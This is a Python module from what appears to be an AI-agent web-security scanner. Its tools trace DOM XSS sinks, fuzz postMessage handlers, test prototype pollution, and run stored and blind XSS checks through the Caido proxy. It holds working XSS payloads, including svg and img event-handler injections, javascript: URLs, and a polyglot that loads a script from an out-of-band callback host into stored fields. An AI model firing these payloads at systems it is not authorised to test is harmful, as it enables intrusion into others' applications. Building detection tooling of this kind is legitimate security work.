"""Browser-Native DOM Sink Tracer, PostMessage Fuzzer & Stored/Blind XSS Engine.

Solves modern Single-Page Application (React, Next.js, Vue) XSS blind spots:
1. ``trace_dom_xss_sinks``: Runtime browser instrumentation hooking ``innerHTML``,
   ``outerHTML``, ``insertAdjacentHTML``, ``document.write``, ``eval``, ``location``,
   and ``window.addEventListener('message')``, plus Client-Side Prototype Pollution
   (CSPP) and DOMPurify mXSS namespace-switch verification.
2. ``audit_stored_and_blind_xss``: Write-then-render Stored XSS and Out-of-Band (OAST)
   Blind XSS pipeline that injects tagged polyglots into JSON/form write endpoints,
   verifies unescaped HTML rendering across view endpoints, and polls OAST callbacks.
"""

from __future__ import annotations

import json
import logging
import re
import secrets
from typing import Any
from urllib.parse import parse_qs, urlencode, urlsplit, urlunsplit

from agents import RunContextWrapper, function_tool

from metis.tools.callbacks.tools import get_recorded_hits, register_callback_route
from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _call as _caido_call
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)

_DOM_HOOK_JS = """
(function() {
    window.__metis_xss = window.__metis_xss || false;
    window.__metis_sink_hits = window.__metis_sink_hits || [];
    window.__metis_cspt_hits = window.__metis_cspt_hits || [];
    window.__metis_pm_listeners = window.__metis_pm_listeners || [];

    function recordSink(sinkName, value) {
        var strVal = String(value || '');
        if (strVal.indexOf('metis_dom_') !== -1 || strVal.indexOf('METIS_XSS') !== -1 || strVal.indexOf('taint_') !== -1) {
            window.__metis_sink_hits.push({
                sink: sinkName,
                value: strVal.slice(0, 300),
                stack: (new Error().stack || '').split('\\n').slice(1, 5).join(' <- ')
            });
        }
    }

    function recordCspt(sinkName, urlVal) {
        var strUrl = String(urlVal || '');
        if (strUrl.indexOf('metis_dom_') !== -1 || strUrl.indexOf('taint_') !== -1 || strUrl.indexOf('..') !== -1) {
            window.__metis_cspt_hits.push({
                sink: sinkName,
                url: strUrl.slice(0, 300),
                stack: (new Error().stack || '').split('\\n').slice(1, 5).join(' <- ')
            });
        }
    }

    try {
        var origAddEvent = window.addEventListener;
        window.addEventListener = function(type, listener, options) {
            if (type === 'message' && typeof listener === 'function') {
                var src = listener.toString().slice(0, 600);
                var checksOrigin = src.indexOf('.origin') !== -1;
                window.__metis_pm_listeners.push({
                    source_snippet: src,
                    checks_origin: checksOrigin
                });
            }
            return origAddEvent.apply(this, arguments);
        };
    } catch (e) {}

    try {
        var elProto = Element.prototype;
        var origInner = Object.getOwnPropertyDescriptor(elProto, 'innerHTML');
        if (origInner && origInner.set) {
            Object.defineProperty(elProto, 'innerHTML', {
                set: function(val) {
                    recordSink('Element.innerHTML', val);
                    return origInner.set.call(this, val);
                },
                get: origInner.get,
                configurable: true
            });
        }
        var origOuter = Object.getOwnPropertyDescriptor(elProto, 'outerHTML');
        if (origOuter && origOuter.set) {
            Object.defineProperty(elProto, 'outerHTML', {
                set: function(val) {
                    recordSink('Element.outerHTML', val);
                    return origOuter.set.call(this, val);
                },
                get: origOuter.get,
                configurable: true
            });
        }
        var origInsert = elProto.insertAdjacentHTML;
        if (origInsert) {
            elProto.insertAdjacentHTML = function(pos, val) {
                recordSink('Element.insertAdjacentHTML', val);
                return origInsert.apply(this, arguments);
            };
        }
    } catch (e) {}

    try {
        var origWrite = document.write;
        document.write = function(val) {
            recordSink('document.write', val);
            return origWrite.apply(this, arguments);
        };
        var origEval = window.eval;
        window.eval = function(val) {
            recordSink('eval', val);
            return origEval.apply(this, arguments);
        };
    } catch (e) {}

    try {
        if (typeof window.fetch === 'function' && !window.fetch.__metis_wrapped) {
            var origFetch = window.fetch;
            var wrappedFetch = function(input, init) {
                var u = (typeof input === 'string') ? input : (input && input.url ? input.url : String(input));
                recordCspt('window.fetch', u);
                return origFetch.apply(this, arguments);
            };
            wrappedFetch.__metis_wrapped = true;
            window.fetch = wrappedFetch;
        }
        if (window.XMLHttpRequest && XMLHttpRequest.prototype && !XMLHttpRequest.prototype.open.__metis_wrapped) {
            var origXhrOpen = XMLHttpRequest.prototype.open;
            var wrappedOpen = function(method, url) {
                recordCspt('XMLHttpRequest.open', url);
                return origXhrOpen.apply(this, arguments);
            };
            wrappedOpen.__metis_wrapped = true;
            XMLHttpRequest.prototype.open = wrappedOpen;
        }
    } catch (e) {}
})();
"""

_PM_KEY_RE = re.compile(r"(?:\be|\bevent|\bmsg|\bmessage)\.data\.([a-zA-Z_$][a-zA-Z0-9_$]{1,35})")
_PM_TYPE_VAL_RE = re.compile(
    r"(?:\be|\bevent|\bmsg|\bmessage)\.data(?:\.[a-zA-Z0-9_$]+)?\s*===?\s*['\"]([^'\"]{1,40})['\"]"
)
_QUERY_PARAM_RE = re.compile(
    r"(?:searchParams\.get|getParameterByName|urlParams\.get|useSearchParams\(\)\.get|query\.)\s*\(?['\"]?([a-zA-Z0-9_.-]{1,35})['\"]?\)?"
)
_CSPT_TEMPLATE_RE = re.compile(
    r"(?:fetch|axios\.(?:get|post|put|delete|patch))\s*\(\s*`([^`]*\$\{[^`]+\}[^`]*)`"
)
_DOM_SINK_RE = re.compile(
    r"(?:dangerouslySetInnerHTML|\.innerHTML\s*=|\.outerHTML\s*=|insertAdjacentHTML\s*\(|document\.write\s*\()"
)


def extract_js_sinks_and_schemas(js_texts: list[str]) -> dict[str, Any]:
    """Statically extract postMessage schemas, query parameter names, and CSPT/DOM sinks from JS/HTML."""
    pm_keys: list[str] = []
    pm_types: list[str] = []
    query_params: list[str] = []
    cspt_templates: list[str] = []
    dom_sinks: list[str] = []

    for text in js_texts:
        if not text:
            continue
        for m in _PM_KEY_RE.finditer(text):
            k = m.group(1)
            if k not in pm_keys:
                pm_keys.append(k)
        for m in _PM_TYPE_VAL_RE.finditer(text):
            v = m.group(1)
            if v not in pm_types:
                pm_types.append(v)
        for m in _QUERY_PARAM_RE.finditer(text):
            qp = m.group(1)
            if qp not in query_params:
                query_params.append(qp)
        for m in _CSPT_TEMPLATE_RE.finditer(text):
            tpl = m.group(1)[:160]
            if tpl not in cspt_templates:
                cspt_templates.append(tpl)
        for m in _DOM_SINK_RE.finditer(text):
            s = m.group(0).strip()
            if s not in dom_sinks:
                dom_sinks.append(s)

    return {
        "postmessage_keys": pm_keys[:20],
        "postmessage_types": pm_types[:15],
        "query_params": query_params[:20],
        "cspt_templates": cspt_templates[:15],
        "dom_sinks": dom_sinks[:15],
    }


def analyze_html_reflection_context(body: str, canary: str) -> list[dict[str, str]]:
    """Determine the exact HTML/JS syntactic context where a canary string is reflected."""
    contexts: list[dict[str, str]] = []
    if not body or canary not in body:
        return contexts

    for match in re.finditer(re.escape(canary), body):
        start = max(0, match.start() - 120)
        end = min(len(body), match.end() + 120)
        prefix = body[start : match.start()]
        snippet = body[start:end]

        if re.search(r"<script[^>]*>[^<]*$", prefix, re.IGNORECASE):
            contexts.append({"context": "inline_script", "snippet": snippet})
        elif re.search(r"(?:href|src|action)\s*=\s*['\"]?$", prefix, re.IGNORECASE):
            contexts.append({"context": "url_attribute", "snippet": snippet})
        elif re.search(r"=\s*\"[^\"]*$", prefix):
            contexts.append({"context": "double_quoted_attribute", "snippet": snippet})
        elif re.search(r"=\s*'[^']*$", prefix):
            contexts.append({"context": "single_quoted_attribute", "snippet": snippet})
        elif re.search(r"<[a-zA-Z0-9_-]+[^>]*$", prefix):
            contexts.append({"context": "unquoted_attribute_or_tag", "snippet": snippet})
        else:
            contexts.append({"context": "html_body", "snippet": snippet})

    return contexts


async def _run_sandbox_dom_tracer(
    sandbox_session: Any,
    target_url: str,
    canary: str,
    js_schema: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Execute runtime DOM sink, CSPT, & postMessage instrumentation inside the sandbox browser."""
    schema = js_schema or {}
    parsed = urlsplit(target_url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    discovered_qps = list(schema.get("query_params") or [])
    param_keys = list(qs.keys()) or ["q", "search", "redirect", "next", "url", "id", "path"]
    for extra_qp in discovered_qps:
        if extra_qp not in param_keys:
            param_keys.append(extra_qp)
    for k in param_keys[:12]:
        qs[k] = [
            f"../../{canary}'\"><svg onload=\"window.__metis_xss='{canary}';document.title='METIS_XSS_VERIFIED'\">{canary}"
        ]
    qs["__proto__[metis_pp]"] = ["polluted"]
    qs["constructor[prototype][metis_pp]"] = ["polluted"]

    fuzzed_url = urlunsplit(
        (
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            urlencode(qs, doseq=True),
            f"{canary}<img src=x onerror=window.__metis_xss='{canary}'>",
        )
    )

    pm_keys = list(schema.get("postmessage_keys") or [])
    pm_types = list(schema.get("postmessage_types") or ["init", "render", "update", "load", "navigate"])
    custom_pm_obj: dict[str, Any] = {
        "type": pm_types[0] if pm_types else "init",
        "url": f"javascript:window.__metis_xss='{canary}'",
        "html": f"<img src=x onerror=window.__metis_xss='{canary}'>{canary}",
        "path": f"../../{canary}",
    }
    for pk in pm_keys:
        if pk not in custom_pm_obj:
            custom_pm_obj[pk] = f"<img src=x onerror=window.__metis_xss='{canary}'>{canary}"

    pm_probe_js = f"""
    {_DOM_HOOK_JS}
    try {{
        // Re-trigger SPA route & hash listeners with DOM and CSPT hooks active
        window.dispatchEvent(new Event('hashchange'));
        window.dispatchEvent(new Event('popstate'));
        var customMsg = {json.dumps(custom_pm_obj)};
        var msgTypes = {json.dumps(pm_types[:6])};
        for (var i = 0; i < msgTypes.length; i++) {{
            var m = Object.assign({{}}, customMsg, {{type: msgTypes[i], action: msgTypes[i]}});
            window.postMessage(m, "*");
            window.postMessage(JSON.stringify(m), "*");
        }}
        window.postMessage(
            "<svg onload=window.__metis_xss='{canary}'>{canary}",
            "*"
        );
    }} catch (e) {{}}
    JSON.stringify({{
        xss_executed: Boolean(window.__metis_xss) || document.title === 'METIS_XSS_VERIFIED',
        xss_val: window.__metis_xss || null,
        title: document.title || '',
        cspp_polluted: ({{}}).metis_pp === 'polluted',
        sink_hits: window.__metis_sink_hits || [],
        cspt_hits: window.__metis_cspt_hits || [],
        postmessage_listeners: window.__metis_pm_listeners || []
    }});
    """

    script = f"""
import json, subprocess, time
url = {json.dumps(fuzzed_url)}
probe_js = {json.dumps(pm_probe_js)}
try:
    subprocess.run(["agent-browser", "open", url], capture_output=True, timeout=25)
    subprocess.run(["agent-browser", "wait", "--load", "networkidle"], capture_output=True, timeout=15)
    p = subprocess.Popen(
        ["agent-browser", "eval", "--stdin"],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True
    )
    out, _ = p.communicate(input=probe_js, timeout=12)
    print(json.dumps({{"ok": True, "eval_out": out.strip(), "fuzzed_url": url}}))
except Exception as e:
    print(json.dumps({{"ok": False, "error": str(e), "fuzzed_url": url}}))
"""
    try:
        exec_res = await sandbox_session.exec("python3", "-c", script, timeout=50)
        if exec_res.ok():
            stdout = exec_res.stdout.decode("utf-8", errors="replace").strip()
            last_line = stdout.splitlines()[-1] if stdout else "{}"
            outer = json.loads(last_line)
            if outer.get("ok"):
                eval_raw = str(outer.get("eval_out") or "")
                # Attempt to parse inner JSON if agent-browser returned stringified JSON
                inner: dict[str, Any] = {}
                for line in reversed(eval_raw.splitlines()):
                    line_clean = line.strip().strip('"').replace('\\"', '"')
                    if line_clean.startswith("{") and line_clean.endswith("}"):
                        try:
                            inner = json.loads(line_clean)
                            break
                        except Exception:  # noqa: BLE001, S110
                            pass
                return {"ran_browser": True, "fuzzed_url": fuzzed_url, **inner}
    except Exception as exc:  # noqa: BLE001
        logger.debug("Sandbox DOM tracer execution error: %s", exc)
    return {"ran_browser": False, "fuzzed_url": fuzzed_url}


@function_tool(timeout=150, strict_mode=False)
async def trace_dom_xss_sinks(
    ctx: RunContextWrapper,
    target_url: str,
    request_id: str | None = None,
) -> str:
    """Trace DOM XSS sinks, Client-Side Path Traversal (CSPT), CSPP, and postMessage handlers in a real browser + HTTP context.

    Hooks ``Element.innerHTML``, ``outerHTML``, ``insertAdjacentHTML``, ``document.write``,
    ``eval``, ``window.fetch``, ``XMLHttpRequest.open``, and ``window.addEventListener('message')``
    in the headless browser while fuzzing URL query parameters, hash fragments, ``__proto__[metis_pp]``
    gadgets, and schema-matched ``postMessage`` events.
    Also performs contextual HTML/JS reflection and ``Content-Security-Policy`` analysis via Caido.

    Args:
        ctx: SDK run context.
        target_url: Full URL of the application page or route to trace.
        request_id: Optional Caido request ID to replay with contextual XSS probes.
    """
    canary = f"metis_dom_{secrets.token_hex(3)}"
    ctx_dict = ctx.context if isinstance(ctx.context, dict) else {}
    sandbox_session = ctx_dict.get("sandbox_session")

    client = await _ctx_client(ctx)
    http_analysis: dict[str, Any] = {}
    js_schema: dict[str, Any] = {}
    exchange_ids: list[str] = []

    if client is not None:

        async def _probe_http_context(caido_client: Any) -> dict[str, Any]:
            base_headers: dict[str, str] = {}
            method = "GET"
            url_to_probe = target_url
            if request_id:
                orig = await caido_api.get_request_with_client(
                    caido_client, request_id, part="request"
                )
                if orig is not None and orig.request.raw is not None:
                    components = caido_api.parse_raw_request(
                        orig.request.raw.decode("utf-8", errors="replace")
                    )
                    method = components["method"]
                    base_headers = dict(components["headers"])
                    url_to_probe = caido_api.full_url_from_components(orig.request, components, {})

            parsed = urlsplit(url_to_probe)
            qs = parse_qs(parsed.query, keep_blank_values=True)
            probe_payload = f"'\"><svg/onload=document.title='METIS_XSS_VERIFIED'>{canary}"
            for k in list(qs.keys()) or ["q", "search", "name"]:
                qs[k] = [probe_payload]
            mut_url = urlunsplit(
                (parsed.scheme, parsed.netloc, parsed.path, urlencode(qs, doseq=True), "")
            )
            conn, raw_bytes = caido_api.build_raw_request(
                method=method,
                url=mut_url,
                headers=base_headers,
                body="",
            )
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            rid = replay_res.get("request_id")
            if rid:
                exchange_ids.append(str(rid))
            r_hdrs = {str(k).lower(): str(v) for k, v in (parsed_resp.get("headers") or {}).items()}
            ct = r_hdrs.get("content-type", "")
            csp = r_hdrs.get("content-security-policy", "")
            b_text = str(parsed_resp.get("body") or "")
            extracted_schema = extract_js_sinks_and_schemas([b_text])
            contexts = analyze_html_reflection_context(b_text, canary)
            unescaped_svg = "<svg/onload=document.title='METIS_XSS_VERIFIED'>" in b_text and (
                "text/html" in ct.lower() or not ct
            )
            return {
                "probe_request_id": rid,
                "status_code": int(parsed_resp.get("status_code") or 0),
                "content_type": ct,
                "csp_header": csp or None,
                "reflection_contexts": contexts,
                "unescaped_executable_html": unescaped_svg,
                "js_schema": extracted_schema,
            }

        try:
            http_analysis = await _caido_call(client, _probe_http_context) or {}
            js_schema = http_analysis.get("js_schema") or {}
        except Exception as exc:  # noqa: BLE001
            logger.debug("HTTP XSS context probe failed: %s", exc)

    browser_res: dict[str, Any] = {"ran_browser": False}
    if sandbox_session is not None and hasattr(sandbox_session, "exec"):
        browser_res = await _run_sandbox_dom_tracer(
            sandbox_session, target_url, canary, js_schema=js_schema
        )

    findings: list[dict[str, Any]] = []
    if browser_res.get("xss_executed"):
        findings.append(
            {
                "severity": "high",
                "type": "dom_xss_browser_verified",
                "indicator": "Active JavaScript execution confirmed in browser DOM (window.__metis_xss / document.title)",
            }
        )
        add_primitive(
            primitive_type="xss_sink",
            value=str(browser_res.get("fuzzed_url") or target_url),
            source_surface=target_url,
            description="Browser-verified DOM XSS execution",
            http_exchange_id=exchange_ids[0] if exchange_ids else None,
        )

    if browser_res.get("cspp_polluted"):
        findings.append(
            {
                "severity": "high",
                "type": "client_side_prototype_pollution",
                "indicator": "Object.prototype polluted in browser via URL query parameter (__proto__[metis_pp])",
            }
        )
        add_primitive(
            primitive_type="prototype_pollution",
            value="__proto__[metis_pp]=polluted",
            source_surface=target_url,
            description="Browser-verified Client-Side Prototype Pollution (CSPP)",
            http_exchange_id=exchange_ids[0] if exchange_ids else None,
        )

    if browser_res.get("cspt_hits"):
        first_cspt = browser_res["cspt_hits"][0]
        findings.append(
            {
                "severity": "medium",
                "type": "client_side_path_traversal",
                "indicator": (
                    f"Untrusted URL/query parameter reached {first_cspt.get('sink')} "
                    f"path: {first_cspt.get('url')}"
                ),
            }
        )
        add_primitive(
            primitive_type="cspt_sink",
            value=str(first_cspt.get("url") or target_url),
            source_surface=target_url,
            description="Client-Side Path Traversal (CSPT) sink reached via query/hash/postMessage",
            http_exchange_id=exchange_ids[0] if exchange_ids else None,
        )

    if http_analysis.get("unescaped_executable_html"):
        findings.append(
            {
                "severity": "high",
                "type": "reflected_xss_html_context",
                "indicator": "Unescaped <svg/onload=...> reflected in text/html response",
                "request_id": http_analysis.get("probe_request_id"),
            }
        )
        add_primitive(
            primitive_type="xss_sink",
            value="<svg/onload=document.title='METIS_XSS_VERIFIED'>",
            source_surface=target_url,
            description="Unescaped HTML tag reflection in text/html response",
            http_exchange_id=str(http_analysis.get("probe_request_id") or ""),
        )

    return json.dumps(
        {
            "success": True,
            "target_url": target_url,
            "canary": canary,
            "browser_trace": browser_res,
            "http_context_analysis": http_analysis,
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        },
        ensure_ascii=False,
        default=str,
    )


@function_tool(timeout=180, strict_mode=False)
async def audit_stored_and_blind_xss(
    ctx: RunContextWrapper,
    write_request_id: str,
    render_request_ids: list[str] | None = None,
    target_fields: list[str] | None = None,
) -> str:
    """Execute Write-Then-Render Stored XSS and Out-of-Band (OAST) Blind XSS testing.

    Solves modern SPA Stored XSS where payloads are submitted via JSON/form ``POST``/``PUT``/``PATCH``
    APIs and rendered on separate view endpoints or internal admin dashboards:
    1. Provisions a live OOB callback route (Interactsh / local) for Blind XSS detection.
    2. Injects a dual-purpose DOM + Blind XSS polyglot into string fields of ``write_request_id``.
    3. Replays ``render_request_ids`` via Caido to detect unescaped HTML rendering in view responses.
    4. Polls OOB callback listeners to catch asynchronous Blind XSS execution.

    Args:
        ctx: SDK run context.
        write_request_id: Caido request ID of a state-changing write endpoint (POST/PUT/PATCH).
        render_request_ids: Optional list of Caido request IDs that render the stored data.
        target_fields: Optional explicit JSON/form field names to inject (auto-detects string
            fields if omitted).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    corr_token = f"bxss-{secrets.token_hex(4)}"
    cb_route = await register_callback_route(
        path=f"/{corr_token}.js",
        response_body="window.__metis_xss='BLIND_XSS_VERIFIED';document.title='METIS_XSS_VERIFIED';",
        content_type="application/javascript",
        correlation_token=corr_token,
    )
    oast_url = str(cb_route.get("tokenized_callback_url") or cb_route.get("endpoint_url") or "")
    polyglot = (
        f"'\"><svg/onload=\"window.__metis_xss='{corr_token}';"
        f'document.title=\'METIS_XSS_VERIFIED\'"><script src="{oast_url}"></script>'
    )

    async def _run_stored_xss(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(
            caido_client, write_request_id, part="request"
        )
        if orig is None or orig.request.raw is None:
            return None
        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        write_url = caido_api.full_url_from_components(orig.request, components, {})
        body = components["body"] or ""

        injected_fields: list[str] = []
        mutated_body = body

        try:
            parsed_json = json.loads(body)
            if isinstance(parsed_json, dict):
                mut_dict = dict(parsed_json)
                for k, v in mut_dict.items():
                    if target_fields and k not in target_fields:
                        continue
                    if isinstance(v, str) and not any(
                        skip in k.lower()
                        for skip in ("id", "token", "csrf", "email", "date", "type")
                    ):
                        mut_dict[k] = polyglot
                        injected_fields.append(k)
                if not injected_fields and target_fields:
                    for tf in target_fields:
                        mut_dict[tf] = polyglot
                        injected_fields.append(tf)
                mutated_body = json.dumps(mut_dict)
        except (json.JSONDecodeError, TypeError, ValueError):
            qs = parse_qs(body, keep_blank_values=True)
            if qs:
                for k in list(qs.keys()):
                    if target_fields and k not in target_fields:
                        continue
                    if not any(skip in k.lower() for skip in ("id", "token", "csrf")):
                        qs[k] = [polyglot]
                        injected_fields.append(k)
                mutated_body = urlencode(qs, doseq=True)

        conn, raw_bytes = caido_api.build_raw_request(
            method=components["method"],
            url=write_url,
            headers=components["headers"],
            body=mutated_body,
        )
        write_replay = await caido_api.replay_send_raw(caido_client, raw=raw_bytes, connection=conn)
        write_parsed = caido_api.parse_raw_response(write_replay.get("response_raw")) or {}
        write_rid = write_replay.get("request_id")
        exchange_ids: list[str] = [str(write_rid)] if write_rid else []

        render_checks: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []

        # Also check if the write response itself is text/html and renders the payload
        w_hdrs = {str(k).lower(): str(v) for k, v in (write_parsed.get("headers") or {}).items()}
        w_ct = w_hdrs.get("content-type", "")
        w_body = str(write_parsed.get("body") or "")
        if corr_token in w_body and "<svg/onload=" in w_body and "text/html" in w_ct.lower():
            findings.append(
                {
                    "severity": "high",
                    "type": "stored_or_reflected_html_xss",
                    "request_id": write_rid,
                    "url": write_url,
                    "indicator": "Unescaped <svg/onload=...> rendered in HTML write response",
                }
            )

        for r_id in (render_request_ids or [])[:15]:
            r_orig = await caido_api.get_request_with_client(
                caido_client, str(r_id), part="request"
            )
            if r_orig is None or r_orig.request.raw is None:
                continue
            r_comp = caido_api.parse_raw_request(
                r_orig.request.raw.decode("utf-8", errors="replace")
            )
            r_url = caido_api.full_url_from_components(r_orig.request, r_comp, {})
            r_conn, r_raw = caido_api.build_raw_request(
                method=r_comp["method"],
                url=r_url,
                headers=r_comp["headers"],
                body=r_comp["body"],
            )
            r_replay = await caido_api.replay_send_raw(caido_client, raw=r_raw, connection=r_conn)
            r_parsed = caido_api.parse_raw_response(r_replay.get("response_raw")) or {}
            r_probe_id = r_replay.get("request_id")
            if r_probe_id:
                exchange_ids.append(str(r_probe_id))
            r_body = str(r_parsed.get("body") or "")
            r_hdrs = {str(k).lower(): str(v) for k, v in (r_parsed.get("headers") or {}).items()}
            r_ct = r_hdrs.get("content-type", "")

            unescaped = "<svg/onload=" in r_body and corr_token in r_body
            persisted_in_json = corr_token in r_body and "json" in r_ct.lower()
            render_checks.append(
                {
                    "source_render_request_id": r_id,
                    "probe_request_id": r_probe_id,
                    "url": r_url,
                    "status_code": int(r_parsed.get("status_code") or 0),
                    "content_type": r_ct,
                    "unescaped_html_execution_sink": unescaped and "html" in r_ct.lower(),
                    "persisted_in_api_json": persisted_in_json,
                }
            )
            if unescaped and ("html" in r_ct.lower() or not r_ct):
                findings.append(
                    {
                        "severity": "high",
                        "type": "stored_xss_verified",
                        "write_request_id": write_rid,
                        "render_request_id": r_probe_id,
                        "url": r_url,
                        "indicator": (
                            f"Stored XSS confirmed: Payload injected at {write_url} rendered "
                            f"unescaped in HTML at {r_url}"
                        ),
                    }
                )
                add_primitive(
                    primitive_type="xss_sink",
                    value=polyglot,
                    source_surface=r_url,
                    description=f"Stored XSS from {write_url} rendered at {r_url}",
                    http_exchange_id=str(r_probe_id) if r_probe_id else None,
                )

        oob_hits = get_recorded_hits(token_filter=corr_token, poll_remote=True)
        if oob_hits:
            findings.append(
                {
                    "severity": "critical",
                    "type": "blind_xss_oob_callback_verified",
                    "write_request_id": write_rid,
                    "indicator": (
                        f"Blind XSS callback executed and fetched external script '{oast_url}'!"
                    ),
                    "oob_hits": oob_hits[:5],
                }
            )

        return {
            "success": True,
            "write_url": write_url,
            "write_request_id": write_rid,
            "write_status_code": int(write_parsed.get("status_code") or 0),
            "injected_fields": injected_fields,
            "correlation_token": corr_token,
            "blind_xss_oast_url": oast_url,
            "render_checks": render_checks,
            "oob_hits_count": len(oob_hits),
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        }

    try:
        res = await _caido_call(client, _run_stored_xss)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_stored_and_blind_xss failed: {exc}"})

    if res is None:
        return json.dumps(
            {"success": False, "error": f"Request {write_request_id} not found in Caido"}
        )
    return json.dumps(res, ensure_ascii=False, default=str)
